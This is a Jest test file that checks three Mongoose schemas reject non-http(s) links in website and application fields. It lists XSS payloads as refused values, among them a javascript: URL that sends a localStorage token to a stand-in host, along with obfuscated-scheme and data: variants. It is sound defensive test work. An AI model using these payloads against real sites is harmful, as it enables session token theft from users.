// A team leader stored "javascript:fetch(...)" as a service's website, and the
// public site served it as a link. Every link a user types is now http(s) only,
// checked by the model, so every write path is covered. Browsers ignore case and
// leading spaces in a scheme and drop tabs and newlines inside it, so those
// spellings are the same attack.
//
// validateSync on the real schemas: no database.
const Service = require('../models/Service');
const Church = require('../models/Church');
const VolunteerRole = require('../models/VolunteerRole');

const PATHS = [
  ['Service', Service, 'contactInfo.website'],
  ['Church', Church, 'contact.website'],
  ['VolunteerRole', VolunteerRole, 'applicationProcess.applicationLink'],
];

const errorAt = (Model, path, value) => {
  const doc = new Model();
  doc.set(path, value);
  return doc.validateSync([path])?.errors?.[path];
};

const REFUSED = [
  "javascript:fetch('https://evil.invalid/?t='+localStorage.acs_token)",
  'JaVaScRiPt:alert(document.domain)',
  '  javascript:alert(1)',
  'java\tscript:alert(1)',
  'java\nscript:alert(1)',
  '\u0001javascript:alert(1)',
  'data:text/html,<script>alert(1)</script>',
  'vbscript:msgbox(1)',
  '//evil.example/x',
  'https://exa mple.org',
  'https://example.org/ x',
  'https://',
];

const ACCEPTED = [
  'https://example.org/path?a=1&b=2',
  'HTTP://Example.ORG',
  ' https://example.org ',
  'www.example.org',
  '',
  null,
];

describe.each(PATHS)('%s %s', (_name, Model, path) => {
  test.each(REFUSED)('refuses %j', (value) => {
    expect(errorAt(Model, path, value)).toBeDefined();
  });

  test.each(ACCEPTED)('accepts %j', (value) => {
    expect(errorAt(Model, path, value)).toBeUndefined();
  });
});

test('a pasted space around a real link is trimmed, not refused', () => {
  const service = new Service({
    contactInfo: { website: ' https://example.org ' },
  });
  expect(service.contactInfo.website).toBe('https://example.org');
});

test('a website typed without a scheme gets https://, as the admin forms do for churches', () => {
  const service = new Service({
    contactInfo: { website: ' www.example.org/hours ' },
  });
  expect(service.contactInfo.website).toBe('https://www.example.org/hours');
});
